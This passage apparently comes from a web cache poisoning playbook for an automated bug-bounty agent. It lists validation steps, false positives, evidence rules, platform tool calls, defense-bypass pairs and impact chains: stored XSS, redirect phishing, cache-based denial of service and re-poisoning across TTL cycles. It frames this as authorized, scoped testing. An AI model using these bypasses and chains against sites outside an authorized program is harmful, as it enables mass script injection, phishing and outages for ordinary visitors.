|-- reflected and cacheable, clean read carries the marker
|   |-- control (busted URL) is clean -> confirmed poisoning (Test 5)
|   +-- control also carries it -> the key ignores your buster; report exposure and stop
|-- only an error state is cacheable
|   +-- CPDoS variant (Test 6): confirm with a clean read of the same asset
|-- a private victim body is served to you
|   +-- not this class: hand to web-cache-deception
|-- the entry appears after a framing probe you sent
    +-- hand to http-desync-and-cache; its safety rules govern
```

## Run order

1. Fingerprint the cache and learn which request parts the key contains (Test 1).
2. Sweep unkeyed headers once per host, with a buster and a marker (Test 2).
3. Sweep excluded parameters, duplicate keys and Fat GET on the pages worth poisoning (Test 3).
4. Run the normalization pairs on the paths that matter (Test 4).
5. Confirm with poison, clean read, control and TTL; purge when lawful (Test 5).
6. Escalate to CPDoS, script or page poisoning, or a framework family only after confirmation
   (Tests 6 to 8).

## Validation

1. The same URL fetched by a request that does not carry the unkeyed input returns the attacker value,
   with a hit class and an `Age` inside the TTL.
2. The control URL (busted, or a different POP) does not carry the value, so the read is the stored
   entry and not the origin recomputing your request.
3. The value is in an impactful context or causes an impactful state: executable script, a redirect
   target, an empty body where a dependency was served, or an error where content was served.
4. TTL, POP and the key shape are recorded, and the observation window is inside the TTL.
5. If the effect is cross-user, the second read came from a different client context: a clean profile,
   a different egress where possible, never the same cookie jar.
6. Purge or purge path is stated, and the test entry is gone or its expiry time is recorded.

## False positives

- The response is not cached: `DYNAMIC` or `BYPASS`, `Cache-Control: private`, or a `Vary` on the
  manipulated input.
- The value is reflected but the response is not cacheable; reflection alone is not poisoning.
- The TTL is too short for a victim to hit it (under a few seconds) and there is no automated
  re-poisoning path; say so rather than claiming mass impact.
- `Vary` includes the manipulated header, so the header is part of the key.
- The response requires an authentication cookie that is itself keyed: the poison never reaches a
  different user.
- Your own client sent `Cache-Control: no-cache` and forced a bypass, making a cached body look
  uncached (or the reverse: a proxy in front of you answered from its own cache).
- The second read was served by a browser cache or a service worker, not the shared cache.
- The marker appeared because you fetched the same URL twice with the same session and the origin
  generated it, not because the edge stored it.
- The edge answers with its own error page for a malformed input and does not store it; a `400` from
  the edge is not a poisoned origin response.
- A shared HIT on a public page with generic content: no attacker-chosen bytes, no impact.
- The variable you changed was actually keyed but the origin ignored it, so both bodies are identical
  for a different reason (the origin does not read the header at all).
- Triager pushback "the victim must request this specific URL": for a keyed buster that is true and it
  weakens the finding; for the clean key it is the class's normal delivery model, so state the traffic.

## Chain to impact

| Chain | Steps | Impact |
|---|---|---|
| Poisoning to stored XSS | Unkeyed host header reflected into a script `src` or HTML, cached for a page every session loads | Script execution for every visitor inside the TTL |
| Poisoning to redirect phishing | Cached `301`/`302` with a `Location` built from an unkeyed host header | Mass redirect to a clone site for credential harvest |
| Poisoning to DoS via empty body | `X-HTTP-Method-Override: HEAD`, or an oversize header, cached on a JS or CSS dependency | Site-wide outage; every page that loads the asset breaks |
| Poisoning to DoS via error caching | `Authorization: garbage` on a CDN-fronted storage endpoint caches `403` | Downloads blocked for all users |
| Poisoning to supply chain | An update or download endpoint poisoned to an error, so users seek the file elsewhere | Malware delivery through user behaviour |
| CRLF injection to full response control | CRLF in an unkeyed header splits the response and caches an attacker body | Complete control of the cached response |
| Poisoning plus deception | Cache a victim's private body via a URL you can fetch: the read belongs to `web-cache-deception` | Session or PII exposure per victim |
| Poisoning plus desync | A framing disagreement seeds the entry: the seeding and safety rules belong to `http-desync-and-cache` | A one-time effect made persistent and mass |

For an account takeover, chain credential exposure (from a poisoned script) with the session it
captures: prove the credential works once, then stop. Report the cache primitive and the chain
separately, and name which owner supplies each half.

## Evidence bar

| Artefact | What it must show | Source |
|---|---|---|
| Poison request | The unkeyed input, the marker, the status and the hit class, byte for byte | `traffic_get` for a proxied request; local transcript for a raw socket |
| Clean read | Same key, no unkeyed input, marker present, hit class and `Age`, different client context | `traffic_get`; `traffic_blob` for a large body |
| Control | Busted URL or second POP without the marker, proving the read is stored | The same client, a fresh request |
| Key and TTL | Which request parts the key contains, and how long the entry lived | Test 1 plus Test 5 polls |
| Impact statement | Who receives the poisoned bytes and what they do with them | The sink analysis, or a browser capture |

Rejected as evidence: a reflection without cacheability; a HIT with generic content; a second request
with the same cookie jar; a browser cache hit; "Age grew" without a clean read carrying the marker; a
public page described as poisoned; an entry you cannot show was stored by your request.

## Platform execution path

1. `chain-building` with `vulnclass="cache-poisoning"` for the chain skeleton and the proof bar
   before spending a round.
2. `program_intel` with `action="scope"` to confirm every host in the sweep is in scope and the class
   is payable; `action="detail"` when severity is contested.
3. `traffic_search` with `host` and `body_contains` (the marker, a header name, the reflected value) to
   find the poison and the clean read already captured; `traffic_get` with the row `id` for the raw
   pair; `traffic_blob` with the `hash` for a large cached body. Reuse before re-sending.
4. `oob_create` when the proof is blind (an ESI fragment fetch, a transformed edge config that calls
   out): read `configured` first, embed `url` or `token.host_hint`, then `oob_hits` with `token`,
   `after_id` and `wait_seconds` until the hit arrives or the budget ends.
5. `browser_session` `action="open"` for a clean profile, `action="navigate"` to the poisoned URL,
   `action="checkpoint"` and `action="screenshot"` for the rendered evidence, `action="har"` when the
   served body's provenance (edge versus origin) matters.
6. `record_fact` once per cache host: `summary` the conclusion, `detail` the key shape, the unkeyed
   input, the hit class and TTL, `evidence` the one line with the marker and the clean read,
   `confidence` `observed` or `inferred`.
7. `report_finding` with `vulnclass`, a title-style `name` within 96 characters, `severity`, `summary`,
   `evidence` (poison plus clean read plus control), `description` (root cause: which input is unkeyed
   and why the response is cacheable), `impact` (who receives the bytes and what it does) and
   `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` and `traffic_refs` roles `baseline` (the
   clean fetch before the poison), `proof` (the clean read after it) and `verification` (the control);
   then `get_finding_traffic` and `update_finding_report` with the version actually read.
9. `honeypot_check` before a wide sweep on an unfamiliar host; `prove_goal` or `goal_met` only when a
   second party would receive attacker bytes, not when a reflection was found.

## Defense-bypass pairs

| Defense | Bypass | Example |
|---|---|---|
| `Vary: X-Forwarded-Host` keys the header | Use a sibling host-override header the app also trusts | `Vary` covers one name; `X-Host`, `Forwarded: host=` and `X-Forwarded-Server` remain unkeyed |
| `Cache-Control: private` on dynamic pages | Find cacheable error pages that reflect unkeyed input | A 404 handler reflects the host header and is stored with `public` |
| The key includes all query parameters | Parameter cloaking with duplicate keys | The origin uses the last value while the cache keys the first |
| WAF blocks `<script>` in headers | Use an event handler or a `javascript:` value | The regex misses non-`<script>` vectors in header values |
| The CDN normalizes `Host` | Inject a port that survives normalization | The port is reflected into absolute URLs in a cached body |
| Short cache TTL | Re-poison on every TTL cycle with a bounded loop | Persistence defeats TTL self-healing |
| A fix applied to one path | Test the same technique on every other route | Fixes are path-scoped, rarely systemic |
| HSTS prevents scheme downgrade | The cached redirect loop is the damage | The loop is the DoS, HSTS is what makes it loop |

## Bypass techniques

- Cache buster discipline first: a unique `?cb=` on every exploratory request, and never poison a
  production key that serves real users. Remove the buster only for the confirmation read on a key you
  control or a host the program marked as safe.
- Case variations: `x-forwarded-host` and `X-Forwarded-Host` can be handled differently by the cache
  and the origin.
- Duplicate headers: first-wins and last-wins differ between the cache and the origin.
- Header-set dependency: some apps read `X-Forwarded-Host` only when `X-Forwarded-For` is also present.
- Request-line form: absolute URL against relative path may key differently.
- Method: a HEAD response can populate a GET entry, or the reverse.
- HTTP/2 to HTTP/1.1 downgrade at the CDN-origin boundary creates header injection surface; the
  framing rules are `http-request-smuggling`'s.
- Encoding depth: double-encoded values (`%252f`, `%250d%250a`) survive single-pass normalizers.

## Corpus basis

| Id | What it establishes in this file |
|---|---|
| `vendor-001` | Cache key and cache rule are computed by a different URL parser than the origin's endpoint mapper, and delimiters are implementation-defined. That is the premise of Test 4's pairs and the reason a single character can change which body is stored under which key. |
| `vendor-009` | A path-prefix rule plus an encoded traversal: the CDN did not decode what the origin decoded, so the authenticated response was stored. The isolation discipline in Test 5 and the boundary to deception come from it. |
| `synack-024` | A cache keys only some request parts, so any reflected part outside the key is an injection point the cache serves to others; cache busters fail on some CDNs. Test 1's key learning, Test 3 and the boundary rule follow. |
| `vendor-028` | A cache can store a body while excluding a controlling header, so a header the origin sends does not protect the stored copy. That is why Test 7 checks the stored bytes rather than the origin headers. |
| `vendor-005` | Channel-first test design: enumerate the observables (status, length, hit class, ETag, timing) before declaring a bug unexploitable. The CPDoS confirmation and the TTL polling follow. |
| `vendor-004` | Parser and semantic ambiguity is the dominant class, and analysis without a test is how a class gets written off. It is why every header row and normalization pair is run and recorded. |
| `synack-063` | Cookie scope decides what a poisoned or taken-over origin can reach. It is the reason the chain table names which principal receives the cached bytes rather than assuming a session. |

## Pro tips

1. Sweep unkeyed headers by hand; in-image automated discovery is not available, and the manual sweep
   from Reconnaissance reproduces what the extension would do.
2. One cache buster per request, and know which side of the key it lands on before you aim a poison at
   a shared key.
3. `Authorization: garbage` on every CDN-fronted cloud storage endpoint is the highest single-probe
   yield in the class.
4. JavaScript file poisoning has the highest impact: one cached file affects every page that loads it.
5. After a fix, retest every other path: cache fixes are path-scoped, not systemic.
6. When only an error is cacheable, CPDoS is the finding; confirm with a clean read of the asset.
7. Double-encoded values defeat single-pass normalizers: test `%252f` and `%250d%250a` where the CDN
   normalizes.
8. When cloud storage sits behind a CDN, the combination is systematically weak: storage has
   header-driven behaviour the CDN does not model.
9. Test the edge cache and the origin micro-cache separately: different keys, different TTLs.
10. Stop after the confirmation. Once an entry carries your marker, further probing only extends the
    exposure.

## Summary

Web cache poisoning exploits the gap between the request parts a cache keys and the parts the origin
uses. The triplet (unkeyed input, response change, cacheability) is the whole pattern. CDN plus cloud
storage, framework version dispatch and edge configuration are recurring sources. Impact ranges from
stored XSS to mass phishing to site-wide DoS. Prove the poison with a clean read, name the key and the
TTL, and hand deception and desync-derived entries to their owners.

## See also

- `web-cache-deception` (the deception differential and the cross-user private read)
- `http-desync-and-cache` (desync-seeded entries, cache interplay, safety rules)
- `http-request-smuggling` (the framing half of a cache seed)
- `http2-desync` (H2 downgrade internals)
- `service-worker-abuse` (client-side cache and interception primitives)
- `parser-differential-kit` (the general one-variable method)
